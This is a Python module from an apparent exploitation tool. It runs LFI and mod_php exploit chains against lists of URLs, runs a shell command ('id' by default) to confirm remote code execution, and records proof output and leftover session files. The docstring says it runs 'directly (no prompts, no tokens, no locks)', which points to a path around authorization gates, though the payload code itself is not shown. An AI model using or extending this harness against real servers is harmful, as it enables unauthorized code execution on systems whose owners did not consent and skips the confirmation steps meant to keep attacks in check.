from __future__ import annotations

import concurrent.futures as cf
import time
import uuid
from typing import Any

from .audit import AuditLogger
from .chains import create_chain
from .chains.base import ChainContext
from .http_client import HttpClient
from .netpolicy import Scope, normalize_url
from .store import Store
from .targets import select_working_url


def run_exploits(urls: list[str], *,
                 chain_name: str = "session-lfi", command: str = "id",
                 timeout: float = 10.0, deadline_s: float = 90.0,
                 max_requests: int = 200, threads: int = 1,
                 auto_cleanup: bool = True, allow_private: bool = False,
                 scope: Scope | None = None, insecure: bool = False,
                 proxy: str | None = None, follow_redirects: bool = False,
                 headers: dict[str, str] | None = None, user_agent: str = "",
                 db_path: str | None = None, audit: AuditLogger | None = None,
                 run_id: str | None = None,
                 chain_kwargs: dict[str, Any] | None = None) -> dict[str, Any]:
    """Run exploitation directly (no prompts, no tokens, no locks)."""
    chain = create_chain(chain_name)
    norm_urls = [normalize_url(u) for u in urls]
    if not norm_urls:
        raise ValueError("No target URLs supplied")

    run_id = run_id or uuid.uuid4().hex
    extra = dict(chain_kwargs or {})
    if chain_name in ("session-lfi", "modphp-oom"):
        extra["command"] = command
    if chain_name == "session-lfi":
        extra["auto_cleanup"] = auto_cleanup

    def _one(u: str) -> dict[str, Any]:
        budget = {"count": 0}
        client = HttpClient(
            timeout=timeout, insecure=insecure, proxy=proxy, scope=scope,
            allow_private=allow_private,
            redirect_mode="same-host" if follow_redirects else "off",
            max_redirects=3, extra_headers=headers or {}, user_agent=user_agent,
            budget=budget, max_requests=max_requests)
        try:
            ctx = ChainContext(client=client, timeout=timeout, deadline_s=deadline_s,
                               start_monotonic=time.monotonic(), max_requests=max_requests,
                               audit=audit, run_id=run_id)
            work_url, scheme_fb = select_working_url(client, u)
            res = chain.execute(url=work_url, context=ctx, **extra).to_dict()
            res["input_target"] = u
            res["scheme_fallback_used"] = scheme_fb
        finally:
            client.close()
        res["run_id"] = run_id
        res["oom_sent"] = False
        return res

    threads = max(1, min(int(threads), 8))
    if threads == 1 or len(norm_urls) == 1:
        results = [_one(u) for u in norm_urls]
    else:
        with cf.ThreadPoolExecutor(max_workers=threads) as pool:
            results = list(pool.map(_one, norm_urls))

    store = Store(db_path) if db_path else None
    for r in results:
        if store is not None and (r.get("cleanup", {}).get("session_file") or r.get("cleanup", {}).get("residual_session_id")):
            store.record_artifact(
                run_id, r["target"], "session_file",
                r.get("cleanup", {}).get("session_file") or "",
                bool(r.get("cleanup", {}).get("verified_removed")),
                r.get("cleanup", {}).get("note", ""))
        if audit is not None:
            audit.log("exploit_target_result", run_id=run_id, target=r["target"],
                      chain=chain_name, status=r["status"], rce_confirmed=r["rce_confirmed"],
                      command=r.get("command"), proof_snippet=(r.get("proof") or "")[:300],
                      cleanup_verified=r.get("cleanup", {}).get("verified_removed"))

    summary = {
        "total": len(results),
        "confirmed": sum(1 for r in results if r["rce_confirmed"]),
        "prereq_not_met": sum(1 for r in results if r["status"] == "PREREQ_NOT_MET"),
        "likely_only": sum(1 for r in results if r["status"] == "LIKELY_EXECUTED"),
        "unverified_or_failed": sum(1 for r in results if not r["rce_confirmed"] and r["status"] not in ("PREREQ_NOT_MET", "LIKELY_EXECUTED")),
        "cleanup_unverified_count": sum(1 for r in results if r.get("cleanup", {}).get("verified_removed") is False),
    }
    out = {
        "run_id": run_id, "action": "exploit", "chain": chain_name,
        "completed_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "command": command if chain_name == "session-lfi" else None,
        "summary": summary, "results": results,
    }
    if store is not None:
        store.save_run(run_id, "exploit", "", out)
    return out
